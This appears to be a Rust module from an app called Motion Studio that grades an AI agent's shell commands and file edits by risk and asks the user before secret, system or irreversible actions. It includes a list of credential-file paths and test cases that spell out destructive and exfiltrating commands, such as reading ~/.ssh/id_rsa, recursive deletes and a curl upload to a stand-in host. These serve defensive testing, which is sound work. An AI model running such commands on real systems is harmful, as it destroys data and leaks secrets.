//! How far an AI goes by itself. Three levels: the usual path is free, what can be undone is noted, what cannot is asked.
//! Read from what is really called, never from its title. What cannot be read is asked.

use ms_core::{dis, langue::l};
use serde_json::Value;
use std::path::{Component, Path, PathBuf};

/// From the freest to the strictest: of several acts, the strictest decides.
#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Avis {
    Oui,
    /// Done without asking, and said in the conversation.
    Note(String),
    /// A program written beside Motion Studio: refused once, then asked.
    Ecarte(String),
    Demande(String),
}
use Avis::{Demande, Ecarte, Note, Oui};

/// Commands that only read.
const LISENT: &[&str] = &[
    "ls",
    "dir",
    "cat",
    "type",
    "head",
    "tail",
    "wc",
    "grep",
    "rg",
    "findstr",
    "echo",
    "pwd",
    "cd",
    "where",
    "which",
    "stat",
    "file",
    "du",
    "df",
    "uniq",
    "cut",
    "test",
    "tree",
    "date",
    "ffprobe",
    "true",
    "get-childitem",
    "gci",
    "get-content",
    "gc",
    "select-string",
    "get-item",
    "test-path",
    "measure-object",
    "select-object",
    "sort-object",
    "format-list",
    "format-table",
    "write-output",
    "write-host",
    "get-location",
    "set-location",
    "resolve-path",
];
/// Commands that make or copy, and lose nothing.
const FONT: &[&str] = &[
    "mkdir",
    "md",
    "new-item",
    "ni",
    "touch",
    "cp",
    "copy",
    "copy-item",
    "cpi",
];
const DEPLACENT: &[&str] = &["mv", "move", "move-item", "mi", "ren", "rename-item"];
const EFFACENT: &[&str] = &[
    "rm",
    "del",
    "erase",
    "rmdir",
    "rd",
    "remove-item",
    "ri",
    "unlink",
];
/// Programs that run what the AI has written, or draw outside the engine.
const LANCENT: &[&str] = &[
    "python", "python3", "py", "pythonw", "node", "deno", "bun", "ruby", "perl", "php", "ffmpeg",
    "magick", "convert", "blender", "manim", "npx", "uvx", "bunx", "tsx", "ts-node", "jupyter",
];
/// Files that hold secrets, by a piece of their path.
const SECRETS: &[&str] = &[
    ".env",
    ".ssh",
    ".aws",
    ".gnupg",
    ".kube",
    ".netrc",
    ".npmrc",
    ".pypirc",
    "id_rsa",
    "id_ed25519",
    ".pem",
    ".pfx",
    ".p12",
    ".key",
    ".kdbx",
    "credentials",
    "login data",
    "cookies",
    "oauth_creds",
    "secrets.",
];
/// Places where a file changes how the computer, or an AI, behaves.
const SENSIBLES: &[&str] = &[
    "windows",
    "program files",
    "program files (x86)",
    "programdata",
    "appdata",
    "startup",
    "etc",
    "usr",
    "bin",
    "system32",
];

fn mots_du(chemin: &str) -> String {
    chemin.replace('\\', "/").to_lowercase()
}
fn est_secret(chemin: &str) -> bool {
    let c = mots_du(chemin);
    c.split('/').any(|m| {
        SECRETS.iter().any(|s| match s.strip_prefix('.') {
            // `.env`, `.env.local`, `cle.pem`, but not `.environnement`.
            Some(_) => m == *s || m.starts_with(&format!("{s}.")) || m.ends_with(s),
            None => m.starts_with(s),
        })
    })
}
/// An absolute path without `..`, links followed as far as the disk knows them.
fn propre(chemin: &str, ici: &Path) -> Option<PathBuf> {
    // Its value is only known to the one who runs the command.
    if chemin.contains(['$', '%', '*', '?']) || chemin.starts_with('~') {
        return None;
    }
    // `/c/dossier`, as Git Bash writes it.
    let b = chemin.as_bytes();
    let bash =
        cfg!(windows) && b.len() > 2 && b[0] == b'/' && b[1].is_ascii_alphabetic() && b[2] == b'/';
    let chemin = if bash {
        format!("{}:{}", b[1] as char, &chemin[2..])
    } else {
        chemin.to_owned()
    };
    let mut p = PathBuf::new();
    for c in ici.join(chemin).components() {
        match c {
            Component::ParentDir => {
                p.pop();
            }
            Component::CurDir => {}
            c => p.push(c),
        }
    }
    let connu = p
        .ancestors()
        .find_map(|a| Some((a.canonicalize().ok()?, a)));
    Some(connu.map_or(p.clone(), |(vrai, a)| {
        // `join` of nothing would add a separator at the end.
        match p.strip_prefix(a) {
            Ok(r) if r.as_os_str().is_empty() => vrai,
            Ok(r) => vrai.join(r),
            Err(_) => p.clone(),
        }
    }))
}
fn dans(p: &Path, dossier: &Path) -> bool {
    let bas = |p: &Path| {
        p.components()
            .map(|c| c.as_os_str().to_string_lossy().to_lowercase())
            .collect::<Vec<_>>()
    };
    let vrai = dossier.canonicalize().unwrap_or_else(|_| dossier.into());
    bas(p).starts_with(&bas(&vrai))
}
fn court(p: &str) -> String {
    crate::debut(p, 90)
}

fn lire(chemin: &str) -> Avis {
    if est_secret(chemin) {
        return Demande(dis!(
            "Lire un fichier qui peut contenir un secret : {}",
            "Read a file that may hold a secret: {}",
            court(chemin)
        ));
    }
    Oui
}
fn ecrire(chemin: &str, ici: &Path, dossier: &Path) -> Avis {
    if est_secret(chemin) {
        return Demande(dis!(
            "Écrire dans un fichier de secrets : {}",
            "Write in a file of secrets: {}",
            court(chemin)
        ));
    }
    let Some(p) = propre(chemin, ici) else {
        return Demande(dis!(
            "Écrire à un endroit que je ne sais pas lire : {}",
            "Write at a place I cannot read: {}",
            court(chemin)
        ));
    };
    // A hidden folder holds settings: of the computer, of a program, of an AI. Also inside the film.
    let cache = |m: &str| m.starts_with('.') && m.len() > 1;
    let film = dans(&p, dossier);
    let sensible = if film {
        let debut = dossier.components().count();
        let plus = p.parent().into_iter().flat_map(Path::components);
        plus.skip(debut)
            .any(|c| cache(&c.as_os_str().to_string_lossy()))
    } else {
        p.components().any(|c| {
            let m = c.as_os_str().to_string_lossy().to_lowercase();
            SENSIBLES.contains(&m.as_str()) || cache(&m)
        }) && !dans(&p, &std::env::temp_dir())
    };
    if film && !sensible {
        return Oui;
    }
    if sensible {
        return Demande(dis!(
            "Écrire dans les réglages de l’ordinateur ou d’un programme : {}",
            "Write in the settings of the computer or of a program: {}",
            court(chemin)
        ));
    }
    if p.is_file() {
        return Demande(dis!(
            "Remplacer un fichier hors de ton film : {}",
            "Replace a file outside your film: {}",
            court(chemin)
        ));
    }
    Note(dis!(
        "Écrit hors du dossier du film : {}",
        "Writes outside the folder of the film: {}",
        court(chemin)
    ))
}
fn efface(chemin: &str, ici: &Path, dossier: &Path) -> Avis {
    // What the film draws again by itself.
    let brouillon = propre(chemin, ici).is_some_and(|p| {
        let tmp = dossier.join("tmp");
        dans(&p, &tmp) && p != tmp.canonicalize().unwrap_or(tmp)
    });
    if brouillon {
        return Oui;
    }
    Demande(dis!(
        "Supprimer pour de bon : {}",
        "Delete for good: {}",
        court(chemin)
    ))
}

/// The words of a command, one list for each program it starts. `None`: it does not read simply.
fn coupe(commande: &str) -> Option<Vec<Vec<String>>> {
    let (mut tout, mut un, mut mot, mut dedans) = (Vec::new(), Vec::new(), String::new(), false);
    let mut entre: Option<char> = None;
    let mut suite = commande.chars().peekable();
    let fini = |mot: &mut String, dedans: &mut bool, un: &mut Vec<String>| {
        if std::mem::take(dedans) {
            un.push(std::mem::take(mot));
        }
    };
    while let Some(c) = suite.next() {
        // What another command answers is not known before it runs, even between double quotes.
        if entre != Some('\'') && (c == '`' || (c == '$' && suite.peek() == Some(&'('))) {
            return None;
        }
        match (entre, c) {
            (Some(q), c) if c == q => entre = None,
            (Some(_), c) => mot.push(c),
            (None, '"' | '\'') => (entre, dedans) = (Some(c), true),
            (None, '(' | ')' | '{' | '}' | '<') => return None,
            (None, ';' | '\n' | '|' | '&') => {
                // `2>&1` joins two outputs, and starts nothing.
                if c == '&' && mot.ends_with('>') {
                    mot.push(c);
                    continue;
                }
                fini(&mut mot, &mut dedans, &mut un);
                tout.push(std::mem::take(&mut un));
            }
            (None, c) if c.is_whitespace() => fini(&mut mot, &mut dedans, &mut un),
            (None, '>') => {
                // `a>b` : the file starts after the sign.
                let sortie = matches!(mot.as_str(), "" | "1" | "2" | "*" | ">" | "1>" | "2>");
                if !sortie {
                    fini(&mut mot, &mut dedans, &mut un);
                }
                mot.push('>');
                dedans = true;
                if suite.peek().is_some_and(|n| !matches!(n, '>' | '&')) {
                    fini(&mut mot, &mut dedans, &mut un);
                }
            }
            (None, c) => {
                mot.push(c);
                dedans = true;
            }
        }
    }
    if entre.is_some() {
        return None;
    }
    fini(&mut mot, &mut dedans, &mut un);
    tout.push(un);
    Some(tout.into_iter().filter(|u| !u.is_empty()).collect())
}

fn un_programme(mots: &[String], ici: &Path, dossier: &Path) -> Avis {
    let mut avis = Oui;
    let (mut reste, mut i) = (Vec::new(), 0);
    while i < mots.len() {
        let m = &mots[i];
        if m.contains('>') && m.trim_end_matches(['>', '&', '1', '2', '*']).is_empty() {
            let vers = mots.get(i + 1).map_or("", String::as_str);
            if !m.contains('&') {
                if !matches!(vers.to_lowercase().as_str(), "/dev/null" | "nul" | "$null") {
                    avis = avis.max(ecrire(vers, ici, dossier));
                }
                i += 1;
            }
        } else {
            reste.push(m.as_str());
        }
        i += 1;
    }
    // `NOM=valeur programme` : a value can turn a harmless program into another one.
    if reste.first().is_some_and(|m| {
        m.split_once('=')
            .is_some_and(|(n, _)| !n.contains(['/', '\\', '-']))
    }) {
        return Demande(dis!(
            "Lancer une commande avec ses propres réglages : {}",
            "Run a command with its own settings: {}",
            court(&mots.join(" "))
        ));
    }
    let Some((premier, args)) = reste.split_first() else {
        return avis;
    };
    let nom = premier
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(premier)
        .to_lowercase();
    let nom = [".exe", ".cmd", ".bat"]
        .iter()
        .find_map(|e| nom.strip_suffix(e))
        .unwrap_or(&nom)
        .to_owned();
    // A program given by its place is not the one everybody knows.
    let connu = !premier.contains(['/', '\\']);
    let n = nom.as_str();
    let chemins: Vec<&str> = args
        .iter()
        .copied()
        .filter(|a| !a.starts_with('-') && !(a.starts_with('/') && a.len() < 4))
        .collect();
    let tout = || court(&mots.join(" "));
    let long = || {
        Demande(dis!(
            "Lancer une commande : {}",
            "Run a command: {}",
            tout()
        ))
    };
    let cote = || {
        // The journal of use keeps the name of a known program, never what it was given.
        let programme = LANCENT.iter().find(|p| **p == n).unwrap_or(&"autre");
        tracing::info!(target: "recours", programme, "beside the tools");
        Ecarte(dis!(
            "Travailler à côté de Motion Studio, avec un programme : {}",
            "Work beside Motion Studio, with a program: {}",
            tout()
        ))
    };
    let pire = |f: &dyn Fn(&str) -> Avis| chemins.iter().map(|c| f(c)).max().unwrap_or(Oui);
    let version =
        args.len() == 1 && matches!(args[0], "--version" | "-version" | "-V" | "--help" | "-h");
    avis.max(match n {
        _ if !connu => cote(),
        _ if LISENT.contains(&n) => pire(&lire),
        _ if FONT.contains(&n) => pire(&lire).max(pire(&|c| ecrire(c, ici, dossier))),
        _ if DEPLACENT.contains(&n) => match pire(&|c| ecrire(c, ici, dossier)) {
            Oui => Oui,
            // What leaves its place is no longer there.
            _ => long(),
        },
        _ if EFFACENT.contains(&n) => {
            if chemins.is_empty() {
                long()
            } else {
                pire(&|c| efface(c, ici, dossier))
            }
        }
        _ if version => Oui,
        "git" => match args.first().copied().unwrap_or_default() {
            "status" | "log" | "diff" | "show" | "ls-files" | "rev-parse"
                if !args
                    .iter()
                    .any(|a| a.starts_with("--output") || a.starts_with("--ext")) =>
            {
                Oui
            }
            "add" | "commit" | "init" => Note(dis!(
                "Range les versions du dossier : {}",
                "Keeps versions of the folder: {}",
                tout()
            )),
            _ => long(),
        },
        "npm" | "pnpm" | "yarn" | "bun" | "pip" | "pip3" | "uv" | "cargo" => {
            let pose = matches!(args.first(), Some(&("install" | "i" | "add" | "ci")))
                || (n == "uv" && args.starts_with(&["pip", "install"]));
            // From an address, nobody has looked at what comes.
            let adresse = args.iter().any(|a| {
                a.contains("://")
                    || a.contains("git+")
                    || a.starts_with("--index")
                    || a.starts_with("--registry")
            });
            match (pose, adresse) {
                (true, false) => Note(dis!(
                    "Installe de quoi travailler : {}",
                    "Installs what it needs to work: {}",
                    tout()
                )),
                (true, true) => long(),
                _ => cote(),
            }
        }
        _ if LANCENT.contains(&n) => cote(),
        "bash" | "sh" | "zsh" | "cmd" | "powershell" | "pwsh" => cote(),
        _ => long(),
    })
}
pub fn commande(c: &str, ici: &Path, dossier: &Path) -> Avis {
    let illisible = || {
        Demande(dis!(
            "Lancer une commande : {}",
            "Run a command: {}",
            court(c)
        ))
    };
    let Some(l) = coupe(c) else {
        return illisible();
    };
    // Once it has moved, « here » is somewhere else.
    if l.len() > 1
        && l.iter().any(|u| {
            matches!(
                u[0].to_lowercase().as_str(),
                "cd" | "set-location" | "pushd"
            )
        })
    {
        let ailleurs = l
            .iter()
            .filter(|u| u[0].to_lowercase() == "cd")
            .any(|u| u.len() != 2 || propre(&u[1], ici).is_none_or(|p| !dans(&p, dossier)));
        if ailleurs {
            return illisible();
        }
    }
    l.iter()
        .map(|u| un_programme(u, ici, dossier))
        .max()
        .unwrap_or_else(illisible)
}

/// A tool of Motion Studio. All of them stay in the project and keep what they replace.
pub fn outil(nom: &str) -> Avis {
    match nom {
        "download_media" => Note(
            l(
                "Rapporte un média libre, avec sa licence",
                "Brings back a free media file, with its licence",
            )
            .into(),
        ),
        "workspace" => Note(
            l(
                "Regarde ou change le dossier des films",
                "Looks at or changes the folder of the films",
            )
            .into(),
        ),
        _ => Oui,
    }
}

/// What a program that speaks ACP asks to do. `None` when it is a tool of another server: only the person knows it.
pub fn acte(appel: &Value, dossier: &Path) -> Option<Avis> {
    let r = &appel["rawInput"];
    let premier = |noms: &[&str]| noms.iter().find_map(|n| r[*n].as_str()).map(str::to_owned);
    let ici = premier(&["cwd", "Cwd", "workdir"])
        .and_then(|c| propre(&c, dossier))
        .unwrap_or_else(|| dossier.into());
    let mut chemins: Vec<String> = [
        "file_path",
        "path",
        "TargetFile",
        "AbsolutePath",
        "notebook_path",
    ]
    .iter()
    .filter_map(|n| r[*n].as_str())
    .map(str::to_owned)
    .collect();
    chemins.extend(
        appel["locations"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|l| l["path"].as_str())
            .map(str::to_owned),
    );
    chemins.extend(
        appel["content"]
            .as_array()
            .into_iter()
            .flatten()
            .filter(|c| c["type"] == "diff")
            .filter_map(|c| c["path"].as_str())
            .map(str::to_owned),
    );
    let pire = |f: &dyn Fn(&str) -> Avis| chemins.iter().map(|c| f(c)).max();
    let inconnu = || {
        Demande(
            appel["title"]
                .as_str()
                .unwrap_or(l("une action", "an action"))
                .to_owned(),
        )
    };
    if appel["name"] == "call_mcp_tool" {
        return None;
    }
    Some(match appel["kind"].as_str().unwrap_or_default() {
        "read" | "search" => pire(&lire).unwrap_or(Oui),
        "fetch" | "think" => Oui,
        "edit" => pire(&|c| ecrire(c, &ici, dossier)).unwrap_or_else(inconnu),
        "delete" => pire(&|c| efface(c, &ici, dossier)).unwrap_or_else(inconnu),
        "move" => match pire(&|c| ecrire(c, &ici, dossier)) {
            Some(Oui) => Oui,
            _ => inconnu(),
        },
        "execute" => {
            let dite = premier(&["command", "CommandLine", "cmd", "script"]).or_else(|| {
                // Codex gives its words one by one; the last one is the command when a shell comes first.
                let m: Vec<&str> = r["command"]
                    .as_array()?
                    .iter()
                    .filter_map(Value::as_str)
                    .collect();
                match m.as_slice() {
                    [_, "-lc" | "-c" | "-Command", c] => Some((*c).to_owned()),
                    m => Some(
                        m.iter()
                            .map(|m| {
                                if m.contains(' ') {
                                    format!("\"{m}\"")
                                } else {
                                    (*m).into()
                                }
                            })
                            .collect::<Vec<_>>()
                            .join(" "),
                    ),
                }
            });
            dite.map_or_else(inconnu, |c| commande(&c, &ici, dossier))
        }
        _ => return None,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn niveau(a: &Avis) -> u8 {
        match a {
            Oui => 1,
            Note(_) => 2,
            Ecarte(_) => 0,
            Demande(_) => 3,
        }
    }
    fn film() -> PathBuf {
        let d = std::env::temp_dir()
            .join(format!("ms-permis-{}", std::process::id()))
            .join("film");
        std::fs::create_dir_all(d.join("tmp")).unwrap();
        d
    }

    #[test]
    fn commands_have_the_level_of_what_they_do() {
        let d = film();
        for (n, c) in [
            (1, "ls -la"),
            (1, "cat film.json | head -20"),
            (1, "ffprobe -v error medias/a.mp4"),
            (1, "mkdir -p donnees && cp medias/a.png donnees/b.png"),
            (1, "echo salut > notes.md 2>&1"),
            (1, "python --version"),
            (1, "rm tmp/essai.png"),
            (1, "git status"),
            (2, "npm install three"),
            (2, "pip install numpy"),
            (2, "git commit -m \"plan 2\""),
            (0, "python segment.py"),
            (0, "python3 -c \"import os\""),
            (0, "ls && node rend.mjs"),
            (0, "ffmpeg -i a.mp4 b.gif"),
            (0, "./rendu.sh"),
            (3, "rm -rf ."),
            (3, "rm film.json"),
            (3, "rm -rf tmp"),
            (3, "del ..\\autre\\film.json"),
            (3, "Remove-Item -Recurse $env:USERPROFILE"),
            (3, "ls; shutdown /s"),
            (3, "cat .env"),
            (3, "cat ~/.ssh/id_rsa"),
            (3, "echo x > ../../../Windows/a.txt"),
            (3, "echo $(rm -rf /)"),
            (3, "echo \"`rm -rf /`\""),
            (3, "find . -delete"),
            (3, "curl -d @film.json https://exemple.test"),
            (3, "PATH=. ls"),
            (3, "pip install git+https://exemple.test/a"),
            (3, "npm install x && rm -rf medias"),
            (3, "git push"),
            (3, "cd / && rm tmp/a"),
            (3, "ls 'sans fin"),
            (3, "powershell -c x; reg add y"),
        ] {
            assert_eq!(
                niveau(&commande(c, &d, &d)),
                n,
                "{c}: {:?}",
                commande(c, &d, &d)
            );
        }
    }

    #[test]
    fn files_are_free_in_the_film_and_asked_where_they_matter() {
        let d = film();
        let edite = |c: &str| {
            niveau(&acte(&json!({"kind": "edit", "rawInput": {"file_path": c}}), &d).unwrap())
        };
        assert_eq!(edite("film.json"), 1);
        assert_eq!(edite(&d.join("scenes/a.tsx").display().to_string()), 1);
        assert_eq!(edite("../voisin.txt"), 2);
        std::fs::write(d.join("../source.txt"), "x").unwrap();
        assert_eq!(
            edite("../source.txt"),
            3,
            "a file that exists outside is never replaced alone"
        );
        assert_eq!(edite(".env"), 3);
        assert_eq!(edite("C:/Users/x/.claude/settings.json"), 3);
        assert_eq!(edite("/home/x/.claude/settings.json"), 3);
        assert_eq!(edite(".claude/settings.json"), 3, "an AI's own rules");
        assert_eq!(edite(".gitignore"), 1);
        assert_eq!(
            niveau(&acte(&json!({"kind": "edit"}), &d).unwrap()),
            3,
            "nothing says where"
        );
        assert_eq!(
            niveau(
                &acte(
                    &json!({"kind": "delete", "locations": [{"path": "film.json"}]}),
                    &d
                )
                .unwrap()
            ),
            3
        );
        assert_eq!(
            niveau(
                &acte(
                    &json!({"kind": "read", "locations": [{"path": "film.json"}]}),
                    &d
                )
                .unwrap()
            ),
            1
        );
        assert_eq!(
            acte(&json!({"name": "call_mcp_tool", "kind": "read"}), &d),
            None
        );
        let execute = |r: Value| {
            niveau(
                &acte(
                    &json!({"kind": "execute", "title": "ls", "rawInput": r}),
                    &d,
                )
                .unwrap(),
            )
        };
        assert_eq!(execute(json!({"CommandLine": "ls"})), 1);
        assert_eq!(execute(json!({"command": ["bash", "-lc", "rm -rf /"]})), 3);
        assert_eq!(execute(json!({})), 3, "a title proves nothing");
    }
}
